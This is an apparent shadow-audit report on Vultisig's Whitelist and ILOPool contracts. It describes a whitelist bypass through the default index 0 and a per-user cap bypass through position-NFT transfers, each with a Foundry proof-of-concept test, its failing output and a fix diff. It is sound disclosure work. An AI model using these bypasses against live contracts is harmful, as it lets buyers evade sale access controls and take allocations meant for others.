# Vultisig — Security Review

| | |
|---|---|
| **Target** | `hardhat-vultisig/contracts/Whitelist.sol` (237 LOC), `src/ILOPool.sol` (469 LOC) |
| **Commit** | [`cb72b1e`](https://github.com/code-423n4/2024-06-vultisig/tree/cb72b1e9053c02a58d874ff376359a83dc3f0742) |
| **Solc** | 0.8.26 (Hardhat contracts), 0.7.6 (`src/` ILO contracts) |

Vultisig is a threshold-signature wallet. The review covers two areas: the VULT token's whitelist gate — `Whitelist.checkWhitelist`, called from `VultisigWhitelisted._beforeTokenTransfer` on transfers out of the Uniswap V3 pool — and the ILO sale pool, where `ILOPool.buy()` enforces a per-user raise cap through the position NFT. Both findings come from a value used as a gate that can be reset by the user: the whitelist index `0`, and the position NFT.

## Findings

| ID | Severity | Title | Location |
|----|----------|-------|----------|
| H-1 | High | Unwhitelisted buyers (index `0`) pass the whitelist check and can buy during the sale | `hardhat-vultisig/contracts/Whitelist.sol#L216-L218` |
| M-2 | Medium | Transferring the position NFT resets `maxCapPerUser` | `src/ILOPool.sol#L143-L152` |

---

### [H-1] Unwhitelisted buyers (index `0`) pass the whitelist check

**Description**

`_addWhitelistedAddress` assigns whitelist indices starting at **1** (`++_whitelistCount`), so an address that was never whitelisted keeps the mapping default of `0`:

```solidity
// Whitelist.sol#L232-L236
function _addWhitelistedAddress(address whitelisted) private {
    if (_whitelistIndex[whitelisted] == 0) {
        _whitelistIndex[whitelisted] = ++_whitelistCount;
    }
}
```

The buy check only rejects indexes **above** the allowed cap:

```solidity
// Whitelist.sol#L216-L218
if (_allowedWhitelistIndex == 0 || _whitelistIndex[to] > _allowedWhitelistIndex) {
    revert NotWhitelisted();
}
```

Once the owner sets `_allowedWhitelistIndex > 0` to open the sale, `_whitelistIndex[to] == 0` for any non-whitelisted address, and `0 > allowedIndex` is **false**. The check does not reject the address, so `_beforeTokenTransfer` lets the pool transfer VULT to it.

**Impact**

 anyone can buy VULT through the Uniswap V3 pool during the whitelist phase, without being whitelisted. The whitelist — the sale's access-control gate — is ineffective for the entire period the owner has opened it. The per-address ETH cap still applies, so an attacker is limited to `_maxAddressCap` (default 3 ETH) per address, but can repeat from arbitrary addresses.

**Proof of concept**

`hardhat-vultisig/test/VultisigWhitelist.H1.t.sol`

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {VultisigWhitelisted} from "../contracts/extensions/VultisigWhitelisted.sol";
import {Whitelist} from "../contracts/Whitelist.sol";
import {MockOracleSuccess} from "../contracts/mocks/MockOracleSuccess.sol";

/**
 * H-1: an address with whitelist index 0 (never whitelisted) can buy during the sale.
 *
 * checkWhitelist() gates buys solely on `from == _pool`, so the address configured as the pool
 * reaches the same code path as Uniswap V3. An EOA stands in for the pool here. Only the
 * whitelist gate is under test — the ETH payment happens on Uniswap, outside these contracts.
 */
contract VultisigWhitelistH1Test is Test {
    VultisigWhitelisted token;
    Whitelist whitelist;
    MockOracleSuccess oracle;

    address constant POOL = address(0xB0E1);
    address constant ATTACKER = address(0xBad);

    uint256 constant BUY_AMOUNT = 1e18;

    function setUp() public {
        token = new VultisigWhitelisted();
        whitelist = new Whitelist();
        oracle = new MockOracleSuccess();

        // Fund the stand-in pool with VULT to sell.
        token.transfer(POOL, 100e18);

        whitelist.setVultisig(address(token));
        token.setWhitelistContract(address(whitelist));
        whitelist.setPool(POOL);
        whitelist.setOracle(address(oracle));
        whitelist.setLocked(false);

        // Owner opens the sale to whitelist index 1.
        whitelist.setAllowedWhitelistIndex(1);
    }

    function test_H1_UnwhitelistedBuyerReceivesTokens() public {
        assertEq(whitelist.whitelistIndex(ATTACKER), 0, "attacker must have index 0 (not whitelisted)");
        assertEq(whitelist.allowedWhitelistIndex(), 1, "sale open to whitelist index 1");

        // Simulate the pool selling VULT to the unwhitelisted address.
        vm.prank(POOL);
        token.transfer(ATTACKER, BUY_AMOUNT);

        // An address that was never whitelisted must not receive tokens during the sale.
        assertEq(
            token.balanceOf(ATTACKER),
            0,
            "BUG: unwhitelisted address (index 0) bought VULT during the whitelist sale"
        );
    }
}
```

**Run**

```bash
cd codebases/2024-06-vultisig/hardhat-vultisig
forge test --match-contract VultisigWhitelistH1Test -vv
```

Expected: `test_H1_UnwhitelistedBuyerReceivesTokens` fails on the balance assertion — the address with index `0` received `1e18` VULT during the sale, when it should have received none.

```
[FAIL: BUG: unwhitelisted address (index 0) bought VULT during the whitelist sale:
  1000000000000000000 != 0] test_H1_UnwhitelistedBuyerReceivesTokens() (gas: 133348)
```

**Recommendation**

Reject index `0` explicitly:

```diff
- if (_allowedWhitelistIndex == 0 || _whitelistIndex[to] > _allowedWhitelistIndex) {
+ if (_whitelistIndex[to] == 0 || _whitelistIndex[to] > _allowedWhitelistIndex) {
      revert NotWhitelisted();
  }
```

---

### [M-2] Transferring the position NFT resets `maxCapPerUser`

**Description**

`maxCapPerUser` is enforced against the position NFT, not the buyer. `buy()` uses `balanceOf(recipient) == 0` as a proxy for "first purchase" and mints a fresh NFT in that case:

```solidity
// ILOPool.sol#L143-L152
if (balanceOf(recipient) == 0) {
    _mint(recipient, (tokenId = _nextId++));
} else {
    tokenId = tokenOfOwnerByIndex(recipient, 0);
}
Position storage _position = _positions[tokenId];
require(raiseAmount <= saleInfo.maxCapPerUser - _position.raiseAmount, "UC");
_position.raiseAmount += raiseAmount;
```

After the buyer transfers their NFT away, `balanceOf(recipient) == 0` again, so the next `buy()` mints a new position with `raiseAmount = 0` — the full cap is available again.

**Impact**

The per-user cap can be bypassed repeatedly by moving position NFTs between addresses. One funded buyer can accumulate an arbitrary multiple of `maxCapPerUser` and take more than their allowed share of the sale.

**Proof of concept**

`test/ILOPool.PoC_M2_NftTransferCapBypass.t.sol`

```solidity
// SPDX-License-Identifier: MIT
pragma solidity =0.7.6;
pragma abicoder v2;

import "./IntegrationTestBase.PoC.sol";
import "../src/interfaces/IILOPool.sol";
import "../src/interfaces/IILOWhitelist.sol";

contract ILOPoolPoC_M2_NftTransferCapBypass is IntegrationTestBasePoC {
    address iloPool;

    function setUp() external {
        _setupBase();
        iloPool = _initPool(PROJECT_OWNER, _getInitPoolParams());
    }

    function _prepareInvestorAndRecipient() internal {
        vm.prank(PROJECT_OWNER);
        address[] memory accounts = new address[](2);
        accounts[0] = INVESTOR;
        accounts[1] = INVESTOR_2;
        IILOWhitelist(iloPool).batchWhitelist(accounts);

        vm.prank(INVESTOR);
        IERC20(USDC).approve(iloPool, 1000000000 ether);
        _writeTokenBalance(USDC, INVESTOR, 1000000000 ether);
    }

    function test_M2_NftTransferResetsMaxCapPerUser() external {
        _prepareInvestorAndRecipient();

        vm.warp(SALE_START + 1);
        vm.prank(INVESTOR);
        (uint256 firstId,) = IILOPool(iloPool).buy(40000 ether, INVESTOR);

        vm.warp(SALE_START + 2);
        vm.prank(INVESTOR);
        vm.expectRevert(bytes("UC"));
        IILOPool(iloPool).buy(40000 ether, INVESTOR);

        vm.prank(INVESTOR);
        IILOPool(iloPool).transferFrom(INVESTOR, INVESTOR_2, firstId);
        assertEq(IILOPool(iloPool).balanceOf(INVESTOR), 0, "investor should hold no position");

        vm.warp(SALE_START + 3);
        vm.prank(INVESTOR);
        (uint256 secondId,) = IILOPool(iloPool).buy(40000 ether, INVESTOR);

        (, uint256 firstRaise,,) = IILOPool(iloPool).positions(firstId);
        (, uint256 secondRaise,,) = IILOPool(iloPool).positions(secondId);
        uint256 totalRaisedByInvestor = firstRaise + secondRaise;

        assertEq(
            totalRaisedByInvestor,
            40000 ether,
            "BUG: transferring the NFT reset maxCapPerUser; investor raised 80000 against a 60000 cap"
        );
    }
}
```

`IntegrationTestBase.PoC.sol` is a copy of the repo's `IntegrationTestBase.sol` with the dead Ankr fork URL replaced with `https://rpc.flashbots.net`; the original is unchanged.

**Run**

```bash
cd codebases/2024-06-vultisig
forge test --match-contract ILOPoolPoC_M2_NftTransferCapBypass -vv
```

Expected: the test fails on the total-bought assertion. The second buy without a transfer is asserted to revert with `UC` and does, so the failure is isolated to the transfer resetting the cap.

```
[FAIL: BUG: transferring the NFT reset maxCapPerUser; investor raised 80000 against a 60000 cap:
  80000000000000000000000 != 40000000000000000000000] test_M2_NftTransferResetsMaxCapPerUser()
```

**Recommendation**

Track the buyer's cumulative raise by address, not by position:

```diff
+ mapping(address => uint256) private _raiseAmountByBuyer;
...
- require(raiseAmount <= saleInfo.maxCapPerUser - _position.raiseAmount, "UC");
+ require(raiseAmount <= saleInfo.maxCapPerUser - _raiseAmountByBuyer[recipient], "UC");
+ _raiseAmountByBuyer[recipient] += raiseAmount;
  _position.raiseAmount += raiseAmount;
```

---

## Comparison with the contest findings

Source: [code-423n4/2024-06-vultisig-findings](https://github.com/code-423n4/2024-06-vultisig-findings) — 227 bug issues; after excluding QA reports, withdrawn/invalid issues and judge-downgraded findings, 172 judged High/Medium issues remain (73 High, 99 Medium). Many of those 172 are duplicates of each other, so the counts below show **how often a theme was reported**, not how many distinct bugs exist. Grouping was done by title keyword and is approximate.

| Theme | Judged issues | This review |
|---|---:|---|
| Whitelist index `0` / `checkWhitelist` bypass | ~27 | **H-1 found** |
| `maxCapPerUser` bypass via NFT/position transfer | ~10 | **M-2 found** |
| `claim()` / fee distribution | ~27 (15 High) | missed |
| Price manipulation / `slot0` / slippage | ~34 | missed |
| Launch DoS / strict `require` / revert | ~27 | missed |
| Missing external `burn()` | ~7 | missed |
| Other (vesting, refunds, misc.) | ~40 | missed |

**What this review found**

Both findings are real and were independently reported in the contest:

- H-1 matches e.g. [#192](https://github.com/code-423n4/2024-06-vultisig-findings/issues/192) — *"`checkWhitelist` may return true for a not-whitelisted account when `_allowedWhitelistIndex`..."* — as well as [#196](https://github.com/code-423n4/2024-06-vultisig-findings/issues/196) and [#202](https://github.com/code-423n4/2024-06-vultisig-findings/issues/202).
- M-2 matches [#194](https://github.com/code-423n4/2024-06-vultisig-findings/issues/194) — *"Investor can mint multiple NFTs and bypass `maxCapPerUser`"* — and [#175](https://github.com/code-423n4/2024-06-vultisig-findings/issues/175), [#160](https://github.com/code-423n4/2024-06-vultisig-findings/issues/160).

This was a shadow audit: no issues were submitted under `SAYED426` in that repo (verified: zero issues by that account).

**What this review missed**

The contest surfaced several large themes outside the two areas I focused on:

- **Fee/claim accounting** — e.g. [#216](https://github.com/code-423n4/2024-06-vultisig-findings/issues/216), [#225](https://github.com/code-423n4/2024-06-vultisig-findings/issues/225), [#227](https://github.com/code-423n4/2024-06-vultisig-findings/issues/227): `feeTaker` receiving more than the actual fees, claim re-adding rewards, and distribution leaving the pool empty.
- **Price and launch safety** — e.g. [#190](https://github.com/code-423n4/2024-06-vultisig-findings/issues/190) (`slot0` manipulation), [#184](https://github.com/code-423n4/2024-06-vultisig-findings/issues/184) (single-sided liquidity manipulation), [#199](https://github.com/code-423n4/2024-06-vultisig-findings/issues/199) and [#198](https://github.com/code-423n4/2024-06-vultisig-findings/issues/198) (launch DoS from strict checks).
- **Token behaviour** — e.g. [#228](https://github.com/code-423n4/2024-06-vultisig-findings/issues/228) and [#223](https://github.com/code-423n4/2024-06-vultisig-findings/issues/223): VULT has no externally callable `burn()`.

The two findings here are genuine, but the coverage was narrow — concentrated on the whitelist gate and the sale-cap check rather than the full contract.
